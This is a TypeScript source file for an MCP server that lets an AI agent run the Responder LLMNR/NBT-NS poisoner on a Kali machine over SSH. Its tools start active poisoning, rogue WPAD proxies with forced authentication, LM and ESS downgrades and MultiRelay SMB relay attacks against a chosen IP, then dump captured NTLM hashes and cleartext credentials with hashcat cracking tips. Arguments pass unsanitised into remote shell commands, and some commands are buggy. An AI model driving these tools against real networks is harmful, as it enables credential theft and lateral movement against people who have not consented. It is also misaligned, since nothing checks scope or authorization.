#!/usr/bin/env node
/**
 * Responder MCP Server
 *
 * MCP server for controlling Responder LLMNR/NBT-NS/mDNS poisoner tool
 * via SSH on a Kali Linux machine.
 *
 * Responder is a penetration testing tool that captures NTLM hashes
 * by poisoning name resolution protocols.
 */

import { Server } from "@modelcontextprotocol/sdk/server/index.js";
import { StdioServerTransport } from "@modelcontextprotocol/sdk/server/stdio.js";
import {
  CallToolRequestSchema,
  ListToolsRequestSchema,
  Tool,
} from "@modelcontextprotocol/sdk/types.js";
import { exec, spawn, ChildProcess } from "child_process";
import { promisify } from "util";

const execAsync = promisify(exec);

// Environment configuration
const KALI_HOST = process.env.KALI_HOST || "kali";
const SSH_USER = process.env.SSH_USER || "root";
const RESPONDER_PATH = process.env.RESPONDER_PATH || "/usr/share/responder/Responder.py";
const RESPONDER_LOGS = process.env.RESPONDER_LOGS || "/usr/share/responder/logs";
const RESPONDER_CONF = process.env.RESPONDER_CONF || "/etc/responder/Responder.conf";

// Track running Responder process
let responderProcess: ChildProcess | null = null;
let responderOutput: string[] = [];

/**
 * Execute SSH command on Kali
 */
async function sshCommand(command: string, timeout: number = 30000): Promise<string> {
  try {
    const { stdout, stderr } = await execAsync(
      `ssh ${SSH_USER}@${KALI_HOST} "${command.replace(/"/g, '\\"')}"`,
      { timeout }
    );
    return stdout || stderr;
  } catch (error: any) {
    if (error.killed) {
      throw new Error(`Command timed out after ${timeout}ms`);
    }
    throw new Error(`SSH command failed: ${error.message}`);
  }
}

/**
 * Start Responder with given options
 */
async function startResponder(options: {
  interface: string;
  analyze?: boolean;
  wpad?: boolean;
  forceWpadAuth?: boolean;
  proxyAuth?: boolean;
  dhcp?: boolean;
  dhcpDns?: boolean;
  dhcpv6?: boolean;
  basic?: boolean;
  fingerprint?: boolean;
  lm?: boolean;
  disableEss?: boolean;
  verbose?: boolean;
  quiet?: boolean;
  externalIp?: string;
  externalIpv6?: string;
}): Promise<string> {
  // Build command line arguments
  const args: string[] = [
    "-I", options.interface
  ];

  if (options.analyze) args.push("-A");
  if (options.wpad) args.push("-w");
  if (options.forceWpadAuth) args.push("-F");
  if (options.proxyAuth) args.push("-P");
  if (options.dhcp) args.push("-d");
  if (options.dhcpDns) args.push("-D");
  if (options.dhcpv6) args.push("--dhcpv6");
  if (options.basic) args.push("-b");
  if (options.fingerprint) args.push("-f");
  if (options.lm) args.push("--lm");
  if (options.disableEss) args.push("--disable-ess");
  if (options.verbose) args.push("-v");
  if (options.quiet) args.push("-Q");
  if (options.externalIp) args.push("-e", options.externalIp);
  if (options.externalIpv6) args.push("-6", options.externalIpv6);

  const command = `sudo python3 ${RESPONDER_PATH} ${args.join(" ")}`;

  // Check if already running
  const checkRunning = await sshCommand("pgrep -f 'Responder.py' || echo 'not running'");
  if (!checkRunning.includes("not running")) {
    return `Responder is already running (PID: ${checkRunning.trim()}). Use responder_stop first.`;
  }

  // Start in background with nohup
  const startCmd = `nohup ${command} > /tmp/responder_output.log 2>&1 & echo $!`;
  const result = await sshCommand(startCmd);
  const pid = result.trim();

  // Wait a moment and check if it started successfully
  await new Promise(resolve => setTimeout(resolve, 2000));

  const verifyRunning = await sshCommand("pgrep -f 'Responder.py' || echo 'failed'");
  if (verifyRunning.includes("failed")) {
    const errorLog = await sshCommand("cat /tmp/responder_output.log 2>/dev/null || echo 'No log available'");
    return `Failed to start Responder. Error: ${errorLog}`;
  }

  return `Responder started successfully!\nPID: ${pid}\nInterface: ${options.interface}\nMode: ${options.analyze ? "Analyze (passive)" : "Active poisoning"}\nCommand: ${command}`;
}

/**
 * Stop Responder
 */
async function stopResponder(): Promise<string> {
  const checkRunning = await sshCommand("pgrep -f 'Responder.py' || echo 'not running'");

  if (checkRunning.includes("not running")) {
    return "Responder is not currently running.";
  }

  const pids = checkRunning.trim().split("\n").filter(p => p);

  // Kill all Responder processes
  await sshCommand(`sudo pkill -f 'Responder.py'`);

  // Verify stopped
  await new Promise(resolve => setTimeout(resolve, 1000));
  const verify = await sshCommand("pgrep -f 'Responder.py' || echo 'stopped'");

  if (verify.includes("stopped")) {
    return `Responder stopped successfully. Killed PIDs: ${pids.join(", ")}`;
  }

  // Force kill if still running
  await sshCommand(`sudo kill -9 ${pids.join(" ")}`);
  return `Responder force-killed. PIDs: ${pids.join(", ")}`;
}

/**
 * Get Responder status
 */
async function getStatus(): Promise<string> {
  const running = await sshCommand("pgrep -af 'Responder.py' || echo 'not running'");

  if (running.includes("not running")) {
    return "Responder Status: NOT RUNNING";
  }

  const recentOutput = await sshCommand("tail -50 /tmp/responder_output.log 2>/dev/null || echo 'No output available'");

  return `Responder Status: RUNNING\n\nProcess Info:\n${running}\n\nRecent Output:\n${recentOutput}`;
}

/**
 * View captured credentials/hashes
 */
async function viewLogs(options: {
  type?: "all" | "ntlmv1" | "ntlmv2" | "cleartext" | "http" | "smb";
  lines?: number;
}): Promise<string> {
  const lineCount = options.lines || 100;
  let logFiles: string;

  switch (options.type) {
    case "ntlmv1":
      logFiles = `${RESPONDER_LOGS}/*NTLMv1*`;
      break;
    case "ntlmv2":
      logFiles = `${RESPONDER_LOGS}/*NTLMv2*`;
      break;
    case "cleartext":
      logFiles = `${RESPONDER_LOGS}/*Cleartext*`;
      break;
    case "http":
      logFiles = `${RESPONDER_LOGS}/*HTTP*`;
      break;
    case "smb":
      logFiles = `${RESPONDER_LOGS}/*SMB*`;
      break;
    default:
      logFiles = `${RESPONDER_LOGS}/*`;
  }

  // List available log files
  const fileList = await sshCommand(`ls -la ${RESPONDER_LOGS}/ 2>/dev/null || echo 'No logs directory'`);

  // Get recent entries
  const logs = await sshCommand(
    `for f in ${logFiles}; do if [ -f "$f" ]; then echo "=== $f ==="; tail -${lineCount} "$f"; fi; done 2>/dev/null || echo 'No matching logs found'`
  );

  return `Responder Logs (${RESPONDER_LOGS})\n\nAvailable Files:\n${fileList}\n\nLog Contents:\n${logs}`;
}

/**
 * Get captured hashes in hashcat/john format
 */
async function getHashes(format: "hashcat" | "john" = "hashcat"): Promise<string> {
  // Find all hash files
  const hashFiles = await sshCommand(`ls -la ${RESPONDER_LOGS}/*.txt 2>/dev/null || echo 'No hash files'`);

  if (hashFiles.includes("No hash files")) {
    return "No hash files found. Responder may not have captured any credentials yet.";
  }

  // Combine all unique hashes
  const hashes = await sshCommand(
    `cat ${RESPONDER_LOGS}/*.txt 2>/dev/null | sort -u`
  );

  const hashCount = hashes.split("\n").filter(h => h.trim()).length;

  return `Captured Hashes (${hashCount} unique)\nFormat: ${format}\n\n${hashes}\n\nTip: For hashcat NTLMv2: hashcat -m 5600 hashes.txt wordlist.txt\nTip: For hashcat NTLMv1: hashcat -m 5500 hashes.txt wordlist.txt`;
}

/**
 * View/modify Responder configuration
 */
async function getConfig(): Promise<string> {
  const config = await sshCommand(`cat ${RESPONDER_CONF}`);
  return `Responder Configuration (${RESPONDER_CONF}):\n\n${config}`;
}

/**
 * Update Responder configuration
 */
async function updateConfig(options: {
  setting: string;
  value: "On" | "Off";
}): Promise<string> {
  // Validate setting
  const validSettings = [
    "SQL", "SMB", "RDP", "Kerberos", "FTP", "POP", "SMTP", "IMAP",
    "HTTP", "HTTPS", "DNS", "LDAP", "DCERPC", "WINRM", "SNMP", "MQTT"
  ];

  if (!validSettings.includes(options.setting)) {
    return `Invalid setting. Valid options: ${validSettings.join(", ")}`;
  }

  // Backup and update config
  await sshCommand(`sudo cp ${RESPONDER_CONF} ${RESPONDER_CONF}.bak`);

  const updateCmd = `sudo sed -i 's/^${options.setting} = .*/^${options.setting} = ${options.value}/' ${RESPONDER_CONF}`;
  await sshCommand(updateCmd);

  const newConfig = await sshCommand(`grep "^${options.setting}" ${RESPONDER_CONF}`);

  return `Configuration updated!\n${options.setting} = ${options.value}\n\nNote: Restart Responder for changes to take effect.`;
}

/**
 * List network interfaces on Kali
 */
async function listInterfaces(): Promise<string> {
  const interfaces = await sshCommand("ip -br addr show");
  return `Available Network Interfaces:\n\n${interfaces}`;
}

/**
 * Clear Responder logs
 */
async function clearLogs(): Promise<string> {
  // Backup logs first
  const timestamp = new Date().toISOString().replace(/[:.]/g, "-");
  await sshCommand(`sudo mkdir -p ${RESPONDER_LOGS}/backup && sudo cp ${RESPONDER_LOGS}/*.txt ${RESPONDER_LOGS}/backup/${timestamp}/ 2>/dev/null || true`);

  // Clear logs
  await sshCommand(`sudo rm -f ${RESPONDER_LOGS}/*.txt`);

  return `Logs cleared. Backup saved to ${RESPONDER_LOGS}/backup/${timestamp}/`;
}

/**
 * Run MultiRelay attack
 */
async function multiRelay(options: {
  targetIp: string;
  user?: string;
  allUsers?: boolean;
}): Promise<string> {
  const multiRelayPath = "/usr/share/responder/tools/MultiRelay.py";

  let args = ["-t", options.targetIp];

  if (options.allUsers) {
    args.push("-u", "ALL");
  } else if (options.user) {
    args.push("-u", options.user);
  }

  const command = `sudo python3 ${multiRelayPath} ${args.join(" ")}`;

  // Start MultiRelay in background
  const startCmd = `nohup ${command} > /tmp/multirelay_output.log 2>&1 & echo $!`;
  const result = await sshCommand(startCmd);

  return `MultiRelay started!\nTarget: ${options.targetIp}\nUser: ${options.user || (options.allUsers ? "ALL" : "not specified")}\nPID: ${result.trim()}\n\nView output: responder_logs with type 'all'`;
}

// Define available tools
const tools: Tool[] = [
  {
    name: "responder_start",
    description: "Start Responder LLMNR/NBT-NS/mDNS poisoner. Captures NTLM hashes by responding to name resolution requests on the network.",
    inputSchema: {
      type: "object",
      properties: {
        interface: {
          type: "string",
          description: "Network interface to use (e.g., eth0, wlan0). Use 'ALL' for all interfaces."
        },
        analyze: {
          type: "boolean",
          description: "Analyze mode - listen without responding (passive reconnaissance)"
        },
        wpad: {
          type: "boolean",
          description: "Start WPAD rogue proxy server"
        },
        forceWpadAuth: {
          type: "boolean",
          description: "Force NTLM/Basic auth on WPAD file retrieval"
        },
        proxyAuth: {
          type: "boolean",
          description: "Force NTLM/Basic auth for proxy connections"
        },
        dhcp: {
          type: "boolean",
          description: "Enable DHCP broadcast response with WPAD injection"
        },
        dhcpDns: {
          type: "boolean",
          description: "Inject DNS server in DHCP response instead of WPAD"
        },
        dhcpv6: {
          type: "boolean",
          description: "Enable DHCPv6 attack mode"
        },
        basic: {
          type: "boolean",
          description: "Return Basic HTTP authentication instead of NTLM"
        },
        fingerprint: {
          type: "boolean",
          description: "Fingerprint hosts that issue NBT-NS/LLMNR queries"
        },
        lm: {
          type: "boolean",
          description: "Force LM hashing downgrade (for legacy systems)"
        },
        disableEss: {
          type: "boolean",
          description: "Force ESS (Extended Session Security) downgrade"
        },
        verbose: {
          type: "boolean",
          description: "Enable verbose output"
        },
        quiet: {
          type: "boolean",
          description: "Quiet mode - minimal output"
        },
        externalIp: {
          type: "string",
          description: "Poison responses with a different IP address"
        },
        externalIpv6: {
          type: "string",
          description: "Poison responses with a different IPv6 address"
        }
      },
      required: ["interface"]
    }
  },
  {
    name: "responder_stop",
    description: "Stop running Responder instance",
    inputSchema: {
      type: "object",
      properties: {}
    }
  },
  {
    name: "responder_status",
    description: "Get current Responder status and recent output",
    inputSchema: {
      type: "object",
      properties: {}
    }
  },
  {
    name: "responder_analyze",
    description: "Start Responder in analyze/passive mode - observes name resolution traffic without poisoning",
    inputSchema: {
      type: "object",
      properties: {
        interface: {
          type: "string",
          description: "Network interface to monitor"
        },
        verbose: {
          type: "boolean",
          description: "Enable verbose output"
        },
        fingerprint: {
          type: "boolean",
          description: "Fingerprint hosts"
        }
      },
      required: ["interface"]
    }
  },
  {
    name: "responder_logs",
    description: "View captured credentials and hashes from Responder logs",
    inputSchema: {
      type: "object",
      properties: {
        type: {
          type: "string",
          enum: ["all", "ntlmv1", "ntlmv2", "cleartext", "http", "smb"],
          description: "Type of logs to view"
        },
        lines: {
          type: "number",
          description: "Number of lines to show (default: 100)"
        }
      }
    }
  },
  {
    name: "responder_hashes",
    description: "Get captured hashes in hashcat/john format for cracking",
    inputSchema: {
      type: "object",
      properties: {
        format: {
          type: "string",
          enum: ["hashcat", "john"],
          description: "Output format for hash cracking tools"
        }
      }
    }
  },
  {
    name: "responder_config",
    description: "View Responder configuration file",
    inputSchema: {
      type: "object",
      properties: {}
    }
  },
  {
    name: "responder_config_update",
    description: "Update Responder configuration (enable/disable protocols)",
    inputSchema: {
      type: "object",
      properties: {
        setting: {
          type: "string",
          enum: ["SQL", "SMB", "RDP", "Kerberos", "FTP", "POP", "SMTP", "IMAP", "HTTP", "HTTPS", "DNS", "LDAP", "DCERPC", "WINRM", "SNMP", "MQTT"],
          description: "Protocol/server to configure"
        },
        value: {
          type: "string",
          enum: ["On", "Off"],
          description: "Enable or disable the setting"
        }
      },
      required: ["setting", "value"]
    }
  },
  {
    name: "responder_interfaces",
    description: "List available network interfaces on the Kali machine",
    inputSchema: {
      type: "object",
      properties: {}
    }
  },
  {
    name: "responder_clear_logs",
    description: "Clear Responder logs (creates backup first)",
    inputSchema: {
      type: "object",
      properties: {}
    }
  },
  {
    name: "responder_multirelay",
    description: "Start MultiRelay for SMB relay attacks (requires Responder with SMB off)",
    inputSchema: {
      type: "object",
      properties: {
        targetIp: {
          type: "string",
          description: "Target IP address to relay credentials to"
        },
        user: {
          type: "string",
          description: "Specific user to relay"
        },
        allUsers: {
          type: "boolean",
          description: "Relay all captured users"
        }
      },
      required: ["targetIp"]
    }
  },
  {
    name: "responder_wpad",
    description: "Start Responder with WPAD rogue proxy server for credential capture",
    inputSchema: {
      type: "object",
      properties: {
        interface: {
          type: "string",
          description: "Network interface"
        },
        forceAuth: {
          type: "boolean",
          description: "Force authentication on WPAD file retrieval"
        },
        proxyAuth: {
          type: "boolean",
          description: "Force proxy authentication"
        },
        verbose: {
          type: "boolean",
          description: "Enable verbose output"
        }
      },
      required: ["interface"]
    }
  }
];

// Create MCP server
const server = new Server(
  {
    name: "responder-mcp",
    version: "1.0.0",
  },
  {
    capabilities: {
      tools: {},
    },
  }
);

// Handle tool listing
server.setRequestHandler(ListToolsRequestSchema, async () => ({
  tools,
}));

// Handle tool execution
server.setRequestHandler(CallToolRequestSchema, async (request) => {
  const { name, arguments: args } = request.params;

  try {
    let result: string;

    switch (name) {
      case "responder_start":
        result = await startResponder({
          interface: args?.interface as string,
          analyze: args?.analyze as boolean,
          wpad: args?.wpad as boolean,
          forceWpadAuth: args?.forceWpadAuth as boolean,
          proxyAuth: args?.proxyAuth as boolean,
          dhcp: args?.dhcp as boolean,
          dhcpDns: args?.dhcpDns as boolean,
          dhcpv6: args?.dhcpv6 as boolean,
          basic: args?.basic as boolean,
          fingerprint: args?.fingerprint as boolean,
          lm: args?.lm as boolean,
          disableEss: args?.disableEss as boolean,
          verbose: args?.verbose as boolean,
          quiet: args?.quiet as boolean,
          externalIp: args?.externalIp as string,
          externalIpv6: args?.externalIpv6 as string,
        });
        break;

      case "responder_stop":
        result = await stopResponder();
        break;

      case "responder_status":
        result = await getStatus();
        break;

      case "responder_analyze":
        result = await startResponder({
          interface: args?.interface as string,
          analyze: true,
          verbose: args?.verbose as boolean,
          fingerprint: args?.fingerprint as boolean,
        });
        break;

      case "responder_logs":
        result = await viewLogs({
          type: args?.type as "all" | "ntlmv1" | "ntlmv2" | "cleartext" | "http" | "smb",
          lines: args?.lines as number,
        });
        break;

      case "responder_hashes":
        result = await getHashes(args?.format as "hashcat" | "john");
        break;

      case "responder_config":
        result = await getConfig();
        break;

      case "responder_config_update":
        result = await updateConfig({
          setting: args?.setting as string,
          value: args?.value as "On" | "Off",
        });
        break;

      case "responder_interfaces":
        result = await listInterfaces();
        break;

      case "responder_clear_logs":
        result = await clearLogs();
        break;

      case "responder_multirelay":
        result = await multiRelay({
          targetIp: args?.targetIp as string,
          user: args?.user as string,
          allUsers: args?.allUsers as boolean,
        });
        break;

      case "responder_wpad":
        result = await startResponder({
          interface: args?.interface as string,
          wpad: true,
          forceWpadAuth: args?.forceAuth as boolean,
          proxyAuth: args?.proxyAuth as boolean,
          verbose: args?.verbose as boolean,
        });
        break;

      default:
        throw new Error(`Unknown tool: ${name}`);
    }

    return {
      content: [
        {
          type: "text",
          text: result,
        },
      ],
    };
  } catch (error: any) {
    return {
      content: [
        {
          type: "text",
          text: `Error: ${error.message}`,
        },
      ],
      isError: true,
    };
  }
});

// Start server
async function main() {
  const transport = new StdioServerTransport();
  await server.connect(transport);
  console.error("Responder MCP server started");
}

main().catch(console.error);
